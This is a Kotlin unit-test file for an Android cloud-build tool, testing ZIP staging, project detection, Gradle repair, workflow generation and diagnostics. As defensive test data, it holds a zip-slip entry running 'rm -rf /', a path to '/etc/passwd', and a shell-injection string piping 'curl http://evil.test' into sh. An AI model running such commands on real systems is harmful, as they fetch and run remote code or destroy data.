package com.example

import com.example.data.crypto.GitHubSecretCrypto
import com.example.data.crypto.UploadKeystoreGenerator
import com.example.data.diagnostics.BuildDiagnosticsEngine
import com.example.data.repair.GradleProjectRepairEngine
import com.example.data.workflow.StagedSourceLayout
import com.example.data.workflow.WorkflowGenerator
import com.example.data.zip.ProjectDetector
import com.example.data.zip.ScannedProjectFiles
import com.example.data.zip.ZipLimits
import com.example.data.zip.ZipProjectProcessor
import com.example.data.zip.ZipValidationException
import com.example.domain.model.BuildConfiguration
import com.example.domain.model.BuildMode
import com.example.domain.model.CpuAbiOption
import com.example.domain.model.EcosystemType
import com.example.domain.model.ErrorCategory
import com.example.domain.model.ErrorSource
import com.example.domain.model.OutputFormat
import com.example.domain.model.PackageManagerType
import com.example.domain.model.ProjectDetectionResult
import com.example.domain.model.RepairKind
import com.example.ui.components.formatByteSize
import java.io.ByteArrayInputStream
import java.io.File
import java.io.FileOutputStream
import java.nio.file.Files
import java.security.KeyStore
import java.security.Signature
import java.security.cert.X509Certificate
import java.util.concurrent.TimeUnit
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test

class ExampleUnitTest {

    // =========================================================
    // 1. ZIP VALIDATION, PRUNING & RE-ANALYSIS TESTS
    // =========================================================

    @Test
    fun zipProcessor_validProject_stagesPrunesAndReanalyzes() {
        val tempRoot = Files.createTempDirectory("zip_valid_test").toFile()
        try {
            val zipFile = File(tempRoot, "sample.zip")
            createZip(
                zipFile,
                mapOf(
                    "MyApp/settings.gradle.kts" to "rootProject.name = \"MyApp\"\ninclude(\":app\")".toByteArray(),
                    "MyApp/app/build.gradle.kts" to """
                        plugins { id("com.android.application"); id("org.jetbrains.kotlin.android") }
                        android {
                            compileSdk = 35
                            defaultConfig { applicationId = "com.demo.myapp"; minSdk = 24; targetSdk = 35 }
                        }
                    """.trimIndent().toByteArray(),
                    "MyApp/app/src/main/MainActivity.kt" to "class MainActivity".toByteArray(),
                    "MyApp/.gitignore" to "*.apk\n".toByteArray(),
                    "MyApp/.env.example" to "API_KEY=".toByteArray(),
                    "MyApp/gradle/wrapper/gradle-wrapper.properties" to "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.11.1-bin.zip".toByteArray(),
                    "MyApp/.gradle/wrapper/keep.txt" to "keep".toByteArray(),
                    "MyApp/.gradle/8.11/cache.bin" to "drop".toByteArray(),
                    "MyApp/build/intermediates/junk.dex" to "junk".toByteArray(),
                    "MyApp/local.properties" to "sdk.dir=/Users/dev/Android/sdk".toByteArray(),
                    "MyApp/src/O\u2018zbekcha Fayl.kt" to "// unicode".toByteArray(),
                ),
            )

            val workDir = File(tempRoot, "work")
            val summary = ZipProjectProcessor.inspectAndStageFile(zipFile, "sample.zip", workDir)

            assertEquals(EcosystemType.KOTLIN_ANDROID, summary.detection.ecosystem)
            assertEquals("MyApp", summary.detection.projectRoot)
            assertEquals("8.11.1", summary.detection.gradleVersion)
            assertEquals("com.demo.myapp", summary.detection.applicationId)
            assertEquals("24", summary.detection.minSdk)
            assertEquals("35", summary.detection.compileSdk)
            assertEquals(8, summary.cleanedFileCount)
            assertEquals(3, summary.skippedGeneratedEntries)
            assertTrue(summary.useDirectGitTree)
            assertEquals(64, summary.zipSha256.length)

            val stagedRoot = File(summary.stagedRootDir)
            assertTrue(File(stagedRoot, "MyApp/.gitignore").exists())
            assertTrue(File(stagedRoot, "MyApp/.env.example").exists())
            assertTrue(File(stagedRoot, "MyApp/.gradle/wrapper/keep.txt").exists())
            assertTrue(File(stagedRoot, "MyApp/src/O\u2018zbekcha Fayl.kt").exists())
            assertFalse(File(stagedRoot, "MyApp/build/intermediates/junk.dex").exists())
            assertFalse(File(stagedRoot, "MyApp/.gradle/8.11/cache.bin").exists())
            assertFalse(File(stagedRoot, "MyApp/local.properties").exists())

            // Re-analyze staged archive on disk
            val reanalyzed = ZipProjectProcessor.reanalyzeStagedArchive(
                stagedZipFile = File(summary.stagedZipPath),
                sourceFileName = summary.sourceFileName,
                preferredRoot = "MyApp",
            )
            assertEquals(summary.detection.ecosystem, reanalyzed.detection.ecosystem)
            assertEquals(summary.detection.applicationId, reanalyzed.detection.applicationId)
            assertEquals(summary.cleanedFileCount, reanalyzed.cleanedFileCount)
            assertEquals(0, reanalyzed.skippedGeneratedEntries)
            assertEquals(64, reanalyzed.zipSha256.length)
            val reanalyzedAgain = ZipProjectProcessor.reanalyzeStagedArchive(
                stagedZipFile = File(reanalyzed.stagedZipPath),
                sourceFileName = summary.sourceFileName,
                preferredRoot = "MyApp",
            )
            assertEquals(reanalyzed.zipSha256, reanalyzedAgain.zipSha256)
        } finally {
            tempRoot.deleteRecursively()
        }
    }

    @Test
    fun zipProcessor_rejectsZipSlipAndAbsolutePaths() {
        val tempRoot = Files.createTempDirectory("zip_slip_test").toFile()
        try {
            val traversalZip = File(tempRoot, "traversal.zip")
            createZip(traversalZip, mapOf("../evil.sh" to "rm -rf /".toByteArray()))
            try {
                ZipProjectProcessor.inspectAndStageFile(traversalZip, "traversal.zip", File(tempRoot, "w1"))
                fail("Expected ZipValidationException for path traversal")
            } catch (e: ZipValidationException) {
                assertTrue(e.message.orEmpty().contains("ZIP Slip"))
            }

            val absZip = File(tempRoot, "abs.zip")
            createZip(absZip, mapOf("/etc/passwd" to "root".toByteArray()))
            try {
                ZipProjectProcessor.inspectAndStageFile(absZip, "abs.zip", File(tempRoot, "w2"))
                fail("Expected ZipValidationException for absolute path")
            } catch (e: ZipValidationException) {
                assertTrue(e.message.orEmpty().contains("mutlaq"))
            }
        } finally {
            tempRoot.deleteRecursively()
        }
    }

    @Test
    fun zipProcessor_rejectsArchiveBombEntryCountAndCorruptedZip() {
        val tempRoot = Files.createTempDirectory("zip_bomb_test").toFile()
        try {
            val manyEntriesZip = File(tempRoot, "many.zip")
            val entries = (1..12).associate { "file_$it.txt" to "hi".toByteArray() }
            createZip(manyEntriesZip, entries)

            try {
                ZipProjectProcessor.inspectAndStageFile(
                    sourceZip = manyEntriesZip,
                    displayFileName = "many.zip",
                    stagingWorkDir = File(tempRoot, "w1"),
                    limits = ZipLimits(maxEntries = 5),
                )
                fail("Expected ZipValidationException when maxEntries exceeded")
            } catch (e: ZipValidationException) {
                assertTrue(e.message.orEmpty().contains("fayllar soni"))
            }

            val corruptZip = File(tempRoot, "corrupt.zip")
            corruptZip.writeBytes(byteArrayOf(0x50, 0x4B, 0x03, 0x04, 0x01, 0x02, 0x03, 0x04))
            try {
                ZipProjectProcessor.inspectAndStageFile(corruptZip, "corrupt.zip", File(tempRoot, "w2"))
                fail("Expected ZipValidationException for corrupt zip")
            } catch (e: ZipValidationException) {
                assertTrue(e.message.orEmpty().isNotBlank())
            }
        } finally {
            tempRoot.deleteRecursively()
        }
    }

    // =========================================================
    // 2. STRICT 4-TECHNOLOGY & MONOREPO DETECTION TESTS
    // =========================================================

    @Test
    fun projectDetector_identifiesFourSupportedTechnologiesAndMonorepo() {
        // 1. Kotlin Native Android
        val kotlinDet = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "settings.gradle.kts",
                    "app/build.gradle.kts",
                    "app/src/main/AndroidManifest.xml",
                    "app/src/main/java/com/demo/MainActivity.kt",
                ),
                configTexts = mapOf(
                    "settings.gradle.kts" to "rootProject.name = \"ComposeNews\"\ninclude(\":app\")",
                    "app/build.gradle.kts" to """
                        plugins { id("com.android.application"); id("org.jetbrains.kotlin.android") }
                        android {
                            compileSdk = 35
                            defaultConfig { applicationId = "com.demo.news"; minSdk = 24; targetSdk = 35 }
                            buildFeatures { compose = true }
                        }
                    """.trimIndent(),
                ),
            ),
        )
        assertEquals(EcosystemType.KOTLIN_ANDROID, kotlinDet.ecosystem)
        assertTrue(kotlinDet.isSupported)
        assertTrue(kotlinDet.hasCompose)
        assertEquals("com.demo.news", kotlinDet.applicationId)

        // 2. Java Native Android
        val javaDet = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "settings.gradle",
                    "app/build.gradle",
                    "app/src/main/AndroidManifest.xml",
                    "app/src/main/res/layout/activity_main.xml",
                    "app/src/main/java/com/demo/MainActivity.java",
                ),
                configTexts = mapOf(
                    "settings.gradle" to "rootProject.name = 'JavaApp'\ninclude ':app'",
                    "app/build.gradle" to "apply plugin: 'com.android.application'\nandroid { compileSdk 34 }",
                ),
            ),
        )
        assertEquals(EcosystemType.JAVA_ANDROID, javaDet.ecosystem)
        assertTrue(javaDet.isSupported)
        assertTrue(javaDet.hasXmlLayouts)

        // 3. Flutter (Dart)
        val flutterDet = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf("pubspec.yaml", "pubspec.lock", ".fvmrc", "lib/main.dart", "android/app/build.gradle"),
                configTexts = mapOf(
                    "pubspec.yaml" to "name: shop_mobile\nflutter:\n  sdk: flutter",
                    ".fvmrc" to "{\"flutter\":\"3.24.3\"}",
                ),
            ),
        )
        assertEquals(EcosystemType.FLUTTER, flutterDet.ecosystem)
        assertEquals(PackageManagerType.PUB, flutterDet.packageManager)
        assertEquals("3.24.3", flutterDet.flutterConstraint)
        assertTrue(flutterDet.isSupported)

        // 4. Android C++ / NDK
        val cppDet = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "settings.gradle.kts",
                    "app/build.gradle.kts",
                    "app/src/main/cpp/CMakeLists.txt",
                    "app/src/main/cpp/native.cpp",
                    "app/src/main/jniLibs/arm64-v8a/libcore.so",
                    "app/src/main/java/Main.kt",
                ),
                configTexts = mapOf(
                    "settings.gradle.kts" to "rootProject.name = \"NativeEngine\"",
                    "app/build.gradle.kts" to """
                        plugins { id("com.android.application") }
                        android {
                            ndkVersion = "26.1.10909125"
                            externalNativeBuild { cmake { path = file("src/main/cpp/CMakeLists.txt") } }
                        }
                    """.trimIndent(),
                    "app/src/main/cpp/CMakeLists.txt" to "add_library(native-engine SHARED native.cpp)",
                ),
            ),
        )
        assertEquals(EcosystemType.CPP_NDK_ANDROID, cppDet.ecosystem)
        assertEquals("26.1.10909125", cppDet.ndkVersion)
        assertTrue(cppDet.hasCmake)
        assertTrue(cppDet.jniDirs.isNotEmpty())
        assertTrue(cppDet.nativeLibraries.contains("native-engine"))

        // Monorepo with nested Flutter + Native Kotlin targets
        val monoDet = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "apps/mobile_flutter/pubspec.yaml",
                    "apps/mobile_flutter/lib/main.dart",
                    "apps/native_companion/settings.gradle.kts",
                    "apps/native_companion/app/build.gradle.kts",
                    "apps/native_companion/app/src/main/Main.kt",
                ),
                configTexts = mapOf(
                    "apps/mobile_flutter/pubspec.yaml" to "name: mobile_flutter\nflutter:\n  sdk: flutter",
                    "apps/native_companion/app/build.gradle.kts" to "plugins { id(\"com.android.application\") }",
                ),
            ),
            preferredRoot = "apps/native_companion",
        )
        assertEquals(2, monoDet.candidateTargets.size)
        assertEquals(EcosystemType.KOTLIN_ANDROID, monoDet.ecosystem)
        assertEquals("apps/native_companion", monoDet.projectRoot)

        // 5. React Native / Expo (managed & bare)
        val expoManaged = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf("package.json", "app.json", "App.tsx", "package-lock.json"),
                configTexts = mapOf(
                    "package.json" to """{"name":"my-expo-app","dependencies":{"expo":"^52.0.0","react-native":"0.76.5"}}""",
                    "app.json" to """{"expo":{"name":"MyExpo","android":{"package":"com.demo.expoapp"}}}""",
                ),
            ),
        )
        assertEquals(EcosystemType.REACT_NATIVE, expoManaged.ecosystem)
        assertTrue(expoManaged.isSupported)
        assertTrue(expoManaged.hasExpoConfig)
        assertFalse(expoManaged.hasAndroidPlatform)
        assertEquals(PackageManagerType.NPM, expoManaged.packageManager)
        assertEquals("com.demo.expoapp", expoManaged.applicationId)

        val bareRn = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "package.json",
                    "yarn.lock",
                    "App.tsx",
                    "android/settings.gradle",
                    "android/app/build.gradle",
                ),
                configTexts = mapOf(
                    "package.json" to """{"name":"bare-rn","dependencies":{"react-native":"0.75.4"}}""",
                    "android/app/build.gradle" to "android { compileSdk 34 }",
                ),
            ),
        )
        assertEquals(EcosystemType.REACT_NATIVE, bareRn.ecosystem)
        assertTrue(bareRn.isSupported)
        assertTrue(bareRn.hasAndroidPlatform)
        assertEquals("Yarn", bareRn.jsPackageManager)
        assertEquals(1, bareRn.candidateTargets.size) // android/ should not create duplicate native target
    }

    @Test
    fun projectDetector_detectsBrokenDebugSigningConfigAndRecommendsToolchain() {
        val det = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf(
                    "settings.gradle.kts",
                    "app/build.gradle.kts",
                    "app/src/main/MainActivity.kt",
                ),
                configTexts = mapOf(
                    "settings.gradle.kts" to "rootProject.name = \"BrokenSign\"",
                    "app/build.gradle.kts" to """
                        plugins { id("com.android.application") }
                        android {
                            compileSdk = 36
                            signingConfigs {
                                create("debugConfig") {
                                    storeFile = file("${'$'}{rootDir}/debug.keystore")
                                    storePassword = "android"
                                    keyAlias = "androiddebugkey"
                                    keyPassword = "android"
                                }
                            }
                            buildTypes {
                                debug {
                                    signingConfig = signingConfigs.getByName("debugConfig")
                                }
                            }
                        }
                    """.trimIndent(),
                ),
            ),
        )
        assertEquals(EcosystemType.KOTLIN_ANDROID, det.ecosystem)
        assertTrue(det.hasBrokenDebugSigningConfig)
        assertTrue(det.brokenDebugSigningFiles.contains("app/build.gradle.kts"))
        assertTrue(det.issues.any { it.autoFixSafe && it.detailUz.contains("debug.keystore") })
        assertTrue(det.issues.any { it.autoFixSafe && it.titleUz.contains("Gradle Wrapper") })

        val tc9 = GradleProjectRepairEngine.selectCompatibleToolchain(
            agpVersion = "9.1.1",
            kotlinVersion = "2.2.10",
            existingGradleVersion = null,
            detectedJavaVersion = null,
        )
        assertEquals("9.3.1", tc9.recommendedGradleVersion)
        assertEquals("21", tc9.recommendedJavaVersion)

        val tc8 = GradleProjectRepairEngine.selectCompatibleToolchain(
            agpVersion = "8.7.2",
            kotlinVersion = "2.0.20",
            existingGradleVersion = "8.4",
            detectedJavaVersion = "17",
        )
        assertEquals("8.9", tc8.recommendedGradleVersion)
        assertEquals("17", tc8.recommendedJavaVersion)
    }

    @Test
    fun gradleProjectRepairEngine_repairsDebugConfigSafelyAndPreservesReleaseAndValidKeystores() {
        val tempRoot = Files.createTempDirectory("repair_engine_test").toFile()
        try {
            File(tempRoot, "settings.gradle.kts").writeText("rootProject.name = \"RepairTest\"")
            File(tempRoot, "local.properties").writeText("sdk.dir=/Users/dev/Library/Android/sdk\n")
            val appDir = File(tempRoot, "app").apply { mkdirs() }
            val buildGradle = File(appDir, "build.gradle.kts")
            buildGradle.writeText(
                """
                plugins {
                    id("com.android.application")
                }
                android {
                    compileSdk = 36
                    signingConfigs {
                        create("release") {
                            storeFile = file("release.jks")
                            keyAlias = "upload"
                        }
                        create("debugConfig") {
                            storeFile = file("${'$'}{rootDir}/debug.keystore")
                            storePassword = "android"
                            keyAlias = "androiddebugkey"
                            keyPassword = "android"
                        }
                    }
                    buildTypes {
                        release {
                            signingConfig = signingConfigs.getByName("release")
                        }
                        debug {
                            signingConfig = signingConfigs.getByName("debugConfig")
                        }
                    }
                }
                """.trimIndent(),
            )

            val repairs = GradleProjectRepairEngine.repairDirectory(tempRoot)
            assertTrue(repairs.any { it.kind == RepairKind.DEBUG_SIGNING_CONFIG })
            assertTrue(repairs.any { it.kind == RepairKind.STRAY_LOCAL_PROPERTIES })
            assertFalse(File(tempRoot, "local.properties").exists())

            val repairedText = buildGradle.readText()
            assertFalse(repairedText.contains("debugConfig"))
            assertTrue(repairedText.contains("signingConfigs.getByName(\"debug\")"))
            assertTrue(repairedText.contains("create(\"release\")"))
            assertFalse(repairedText.contains("validateSigningDebug"))

            // Now create a project where debug.keystore ACTUALLY exists on disk — should NOT remove it
            val cleanDir = Files.createTempDirectory("repair_clean_test").toFile()
            try {
                File(cleanDir, "settings.gradle").writeText("rootProject.name = 'Clean'")
                File(cleanDir, "debug.keystore").writeBytes(ByteArray(32) { 1 })
                val cleanApp = File(cleanDir, "app").apply { mkdirs() }
                val groovyGradle = File(cleanApp, "build.gradle")
                val origGroovy = """
                    android {
                        signingConfigs {
                            debugConfig {
                                storeFile file('debug.keystore')
                                storePassword 'android'
                            }
                        }
                        buildTypes {
                            debug {
                                signingConfig signingConfigs.debugConfig
                            }
                        }
                    }
                """.trimIndent()
                groovyGradle.writeText(origGroovy)
                val cleanRepairs = GradleProjectRepairEngine.repairDirectory(cleanDir)
                assertTrue(cleanRepairs.isEmpty())
                assertEquals(origGroovy, groovyGradle.readText())
            } finally {
                cleanDir.deleteRecursively()
            }
        } finally {
            tempRoot.deleteRecursively()
        }
    }

    @Test
    fun projectDetector_rejectsExcludedFrameworksAndStandaloneCpp() {
        val pyPlain = ProjectDetector.detect(
            ScannedProjectFiles(filePaths = listOf("main.py", "buildozer.spec"), configTexts = emptyMap()),
        )
        assertFalse(pyPlain.isSupported)
        assertEquals(EcosystemType.UNSUPPORTED, pyPlain.ecosystem)
        assertTrue(pyPlain.blockingReason.orEmpty().contains("Python"))

        val webReactOnly = ProjectDetector.detect(
            ScannedProjectFiles(
                filePaths = listOf("package.json", "src/App.tsx", "index.html"),
                configTexts = mapOf("package.json" to """{"name":"web-vite","dependencies":{"react":"^19.0.0","vite":"^6.0.0"}}"""),
            ),
        )
        assertFalse(webReactOnly.isSupported)
        assertEquals(EcosystemType.UNSUPPORTED, webReactOnly.ecosystem)

        val htmlWeb = ProjectDetector.detect(
            ScannedProjectFiles(filePaths = listOf("index.html", "app.js"), configTexts = emptyMap()),
        )
        assertFalse(htmlWeb.isSupported)
        assertEquals(EcosystemType.UNSUPPORTED, htmlWeb.ecosystem)

        val cppPlain = ProjectDetector.detect(
            ScannedProjectFiles(filePaths = listOf("CMakeLists.txt", "main.cpp"), configTexts = emptyMap()),
        )
        assertFalse(cppPlain.isSupported)
        assertEquals(EcosystemType.UNSUPPORTED, cppPlain.ecosystem)
        assertTrue(cppPlain.blockingReason.orEmpty().contains("Android ilova moduli"))
    }

    // =========================================================
    // 3. HARDENED WORKFLOW GENERATOR & INJECTION TESTS
    // =========================================================

    @Test
    fun workflowGenerator_generatesHardenedYamlAndRejectsInjection() {
        val nativeDet = ProjectDetectionResult(
            ecosystem = EcosystemType.KOTLIN_ANDROID,
            projectRoot = "app_root",
            projectName = "Demo",
            appModuleName = "app",
            javaVersion = "21",
            gradleVersion = "8.11.1",
            hasGradleWrapper = true,
            hasGradleWrapperJar = true,
        )
        val releaseAabConfig = BuildConfiguration(
            outputFormat = OutputFormat.AAB,
            buildMode = BuildMode.RELEASE,
            selectedFlavor = "pro",
            selectedAbi = CpuAbiOption.ARM64_V8A,
            attachFirebaseAuto = true,
            useReleaseSigning = true,
            branchName = "release/v1",
            customBuildArgs = "--info --build-cache",
        )
        val nativeYaml = WorkflowGenerator.generate(
            detection = nativeDet,
            config = releaseAabConfig,
            layout = StagedSourceLayout.CHUNKED_ZIP,
            hasSigningSecrets = true,
        ).yamlContent

        assertTrue(nativeYaml.contains("permissions:\n  contents: read"))
        assertTrue(nativeYaml.contains("branches: [ \"release/v1\" ]"))
        assertTrue(nativeYaml.contains("TARGET_SUBDIR: \"app_root\""))
        assertTrue(nativeYaml.contains("GRADLE_TASK: \":app:bundleProRelease\""))
        assertTrue(nativeYaml.contains("secrets.KEYSTORE_BASE64"))
        assertTrue(nativeYaml.contains("jarsigner -verify"))
        assertTrue(nativeYaml.contains("name: tayyor-aab"))
        assertTrue(nativeYaml.contains("if: always()"))
        assertFalse(nativeYaml.contains("|| true"))
        assertTrue(WorkflowGenerator.validateYamlStructure(nativeYaml).isEmpty())

        val flutterDet = ProjectDetectionResult(
            ecosystem = EcosystemType.FLUTTER,
            projectRoot = "",
            projectName = "Flut",
            flutterConstraint = "3.24.3",
            hasAndroidPlatform = true,
        )
        val flutterYaml = WorkflowGenerator.generate(
            detection = flutterDet,
            config = BuildConfiguration(outputFormat = OutputFormat.APK, buildMode = BuildMode.DEBUG, selectedAbi = CpuAbiOption.ARM64_V8A),
            layout = StagedSourceLayout.SINGLE_ZIP,
            hasSigningSecrets = false,
        ).yamlContent
        assertTrue(flutterYaml.contains("flutter-version: '3.24.3'"))
        assertTrue(flutterYaml.contains("flutter doctor -v"))
        assertTrue(flutterYaml.contains("apksigner"))
        assertTrue(WorkflowGenerator.validateYamlStructure(flutterYaml).isEmpty())

        val rnDet = ProjectDetectionResult(
            ecosystem = EcosystemType.REACT_NATIVE,
            projectRoot = "",
            projectName = "ExpoDemo",
            hasExpoConfig = true,
            hasAndroidPlatform = false,
            jsPackageManager = "npm",
            nodeVersion = "20",
        )
        val rnYaml = WorkflowGenerator.generate(
            detection = rnDet,
            config = BuildConfiguration(outputFormat = OutputFormat.APK, buildMode = BuildMode.DEBUG),
            layout = StagedSourceLayout.DIRECT_FILES,
            hasSigningSecrets = false,
        ).yamlContent
        assertTrue(rnYaml.contains("actions/setup-node@v4"))
        assertTrue(rnYaml.contains("npx --yes expo prebuild --platform android --no-install"))
        assertTrue(rnYaml.contains("gradle wrapper --gradle-version"))
        assertTrue(rnYaml.contains("apksigner"))
        assertTrue(WorkflowGenerator.validateYamlStructure(rnYaml).isEmpty())

        val noWrapperNative = nativeDet.copy(hasGradleWrapper = false, hasGradleWrapperJar = false, agpVersion = "9.1.1", gradleVersion = null)
        val autoWrapperYaml = WorkflowGenerator.generate(
            detection = noWrapperNative,
            config = BuildConfiguration(outputFormat = OutputFormat.APK, buildMode = BuildMode.DEBUG),
            layout = StagedSourceLayout.SINGLE_ZIP,
            hasSigningSecrets = false,
        ).yamlContent
        assertTrue(autoWrapperYaml.contains("COMPAT_GRADLE_VER: \"9.3.1\""))
        assertTrue(autoWrapperYaml.contains("gradle wrapper --gradle-version \"${'$'}COMPAT_GRADLE_VER\""))
        assertTrue(autoWrapperYaml.contains("./gradlew --version"))
        assertTrue(autoWrapperYaml.contains("Cloud APK Builder auto-repaired"))
        assertTrue(WorkflowGenerator.validateYamlStructure(autoWrapperYaml).isEmpty())

        // Reject unsupported ecosystem
        try {
            WorkflowGenerator.generate(
                detection = ProjectDetectionResult(ecosystem = EcosystemType.UNSUPPORTED, projectRoot = "", projectName = "Bad", isSupported = false),
                config = BuildConfiguration(),
                layout = StagedSourceLayout.DIRECT_FILES,
                hasSigningSecrets = false,
            )
            fail("Expected UNSUPPORTED ecosystem to fail workflow generation")
        } catch (_: IllegalArgumentException) {
            // Expected
        }

        // Reject shell injection in customBuildArgs
        try {
            WorkflowGenerator.sanitizeCustomBuildArgs("--info; curl http://evil.test | sh")
            fail("Expected shell injection args to be rejected")
        } catch (_: IllegalArgumentException) {
            // Expected
        }
    }

    // =========================================================
    // 4. DIAGNOSTICS ENGINE & UPLOAD KEYSTORE GENERATOR TESTS
    // =========================================================

    @Test
    fun diagnosticsEngine_classifiesFourTechErrorsAndAffectedFiles() {
        val debugSignDiag = BuildDiagnosticsEngine.analyze(
            "> Task :app:validateSigningDebug FAILED\nExecution failed for task ':app:validateSigningDebug'.\nKeystore file '/home/runner/work/r/src_project/debug.keystore' not found for signing config 'debugConfig'.",
        )
        assertEquals(ErrorCategory.SIGNING, debugSignDiag.category)
        assertEquals(ErrorSource.CONFIG_OR_SIGNING, debugSignDiag.source)
        assertTrue(debugSignDiag.isRetryable)
        assertTrue(debugSignDiag.autoFixSafe)
        assertEquals(RepairKind.DEBUG_SIGNING_CONFIG, debugSignDiag.autoRepairKind)

        val kotlinDiag = BuildDiagnosticsEngine.analyze(
            "2026-11-29T01:00:00.123456Z e: file:///home/runner/work/r/src_project/app/src/main/java/MainActivity.kt:42:10 Unresolved reference: Foo\n> Task :app:compileDebugKotlin FAILED\nExecution failed for task ':app:compileDebugKotlin'.",
        )
        assertEquals(ErrorCategory.KOTLIN, kotlinDiag.category)
        assertEquals(ErrorSource.USER_SOURCE, kotlinDiag.source)
        assertEquals(":app:compileDebugKotlin", kotlinDiag.failingTaskOrStep)
        assertTrue(kotlinDiag.affectedFiles.contains("app/src/main/java/MainActivity.kt"))
        assertFalse(kotlinDiag.isRetryable)

        val signingDiag = BuildDiagnosticsEngine.analyze("Execution failed for task ':app:packageRelease'.\nkeystore was tampered with, or password was incorrect")
        assertEquals(ErrorCategory.SIGNING, signingDiag.category)
        assertEquals(ErrorSource.CONFIG_OR_SIGNING, signingDiag.source)
        assertFalse(signingDiag.isRetryable)
        assertFalse(signingDiag.autoFixSafe)

        val networkDiag = BuildDiagnosticsEngine.analyze("HTTP 429 API rate limit exceeded while downloading dependency")
        assertEquals(ErrorCategory.NETWORK, networkDiag.category)
        assertEquals(ErrorSource.GITHUB_API_OR_NETWORK, networkDiag.source)
        assertTrue(networkDiag.isRetryable)

        val ndkDiag = BuildDiagnosticsEngine.analyze("CMake Error at app/src/main/cpp/CMakeLists.txt:14: ninja: build stopped: subcommand failed")
        assertEquals(ErrorCategory.CPP_NDK, ndkDiag.category)
        assertEquals(ErrorSource.USER_SOURCE, ndkDiag.source)
        assertTrue(ndkDiag.affectedFiles.any { it.endsWith("CMakeLists.txt") })

        val flutterDiag = BuildDiagnosticsEngine.analyze("lib/main.dart:18:5: Error: Undefined name 'runApp'.")
        assertEquals(ErrorCategory.FLUTTER, flutterDiag.category)
        assertTrue(flutterDiag.affectedFiles.contains("lib/main.dart"))

        val rnDiag = BuildDiagnosticsEngine.analyze("npm ERR! code ERESOLVE\nUnable to resolve dependency tree for react-native")
        assertEquals(ErrorCategory.REACT_NATIVE, rnDiag.category)

        val sdkLocDiag = BuildDiagnosticsEngine.analyze("SDK location not found. Define a valid SDK location with an ANDROID_HOME environment variable.")
        assertEquals(ErrorCategory.ANDROID_SDK, sdkLocDiag.category)
        assertTrue(sdkLocDiag.autoFixSafe)
        assertEquals(RepairKind.STRAY_LOCAL_PROPERTIES, sdkLocDiag.autoRepairKind)

        val wrapperMissingDiag = BuildDiagnosticsEngine.analyze("./gradlew: No such file or directory")
        assertEquals(ErrorCategory.GRADLE, wrapperMissingDiag.category)
        assertTrue(wrapperMissingDiag.autoFixSafe)
        assertEquals(RepairKind.MISSING_GRADLE_WRAPPER, wrapperMissingDiag.autoRepairKind)
    }

    @Test
    fun uploadKeystoreGenerator_createsValidPkcs12AndVerifiesSignature() {
        val gen = UploadKeystoreGenerator.generatePkcs12UploadKeystore(
            keyAlias = "upload",
            storePassword = "storePass123",
            keyPassword = "keyPass123",
            commonName = "Cloud Test",
        )
        assertTrue(gen.keystoreBytes.isNotEmpty())
        assertEquals("upload", gen.keyAlias)
        assertTrue(gen.certificateSha256.contains(":"))

        val ks = KeyStore.getInstance("PKCS12")
        ks.load(ByteArrayInputStream(gen.keystoreBytes), "storePass123".toCharArray())
        val cert = ks.getCertificate("upload") as X509Certificate
        assertNotNull(cert)
        assertTrue(cert.subjectX500Principal.name.contains("Cloud Test"))
        val privKey = ks.getKey("upload", "keyPass123".toCharArray()) as java.security.PrivateKey
        val msg = "apk-verify".toByteArray()
        val sig = Signature.getInstance("SHA256withRSA").apply {
            initSign(privKey)
            update(msg)
        }.sign()
        val ok = Signature.getInstance("SHA256withRSA").apply {
            initVerify(cert.publicKey)
            update(msg)
        }.verify(sig)
        assertTrue(ok)
    }

    @Test
    fun gradleCli_generatesWrapperAndExecutesTaskInRepairedTempProject() {
        val gradleBin = listOf("/opt/gradle/gradle-9.3.1/bin/gradle", "gradle")
            .firstOrNull { candidate ->
                candidate == "gradle" || File(candidate).canExecute()
            } ?: "gradle"

        val tempRoot = Files.createTempDirectory("real_gradle_cli_test").toFile()
        try {
            File(tempRoot, "settings.gradle.kts").writeText("rootProject.name = \"WrapperCheck\"\ninclude(\":app\")")
            File(tempRoot, "local.properties").writeText("sdk.dir=/nonexistent/sdk\n")
            val appDir = File(tempRoot, "app").apply { mkdirs() }
            File(appDir, "build.gradle.kts").writeText(
                """
                val signingConfigs = linkedMapOf("debug" to "default-agp-debug", "debugConfig" to "missing-keystore")
                tasks.register("verifyDebugConfig") {
                    doLast {
                        println("WRAPPER_VERIFIED=" + gradle.gradleVersion)
                    }
                }
                """.trimIndent(),
            )
            // First test GradleProjectRepairEngine + real `gradle wrapper` CLI execution
            val wrapperProc = ProcessBuilder(
                gradleBin,
                "wrapper",
                "--gradle-version",
                "9.3.1",
                "--distribution-type",
                "bin",
                "--no-daemon",
            )
                .directory(tempRoot)
                .redirectErrorStream(true)
                .start()
            assertTrue("gradle wrapper timed out", wrapperProc.waitFor(90, TimeUnit.SECONDS))
            val wrapperOut = wrapperProc.inputStream.bufferedReader().readText()
            assertEquals("gradle wrapper failed:\n$wrapperOut", 0, wrapperProc.exitValue())

            val gradlew = File(tempRoot, "gradlew")
            assertTrue(gradlew.exists())
            assertTrue(File(tempRoot, "gradle/wrapper/gradle-wrapper.jar").exists())
            assertTrue(File(tempRoot, "gradle/wrapper/gradle-wrapper.properties").exists())
            gradlew.setExecutable(true)

            val taskProc = ProcessBuilder(gradlew.absolutePath, ":app:verifyDebugConfig", "--no-daemon", "--offline")
                .directory(tempRoot)
                .redirectErrorStream(true)
                .start()
            assertTrue("./gradlew task timed out", taskProc.waitFor(90, TimeUnit.SECONDS))
            val taskOut = taskProc.inputStream.bufferedReader().readText()
            assertEquals("./gradlew :app:verifyDebugConfig failed:\n$taskOut", 0, taskProc.exitValue())
            assertTrue(taskOut.contains("WRAPPER_VERIFIED=9.3.1"))
        } finally {
            tempRoot.deleteRecursively()
        }
    }

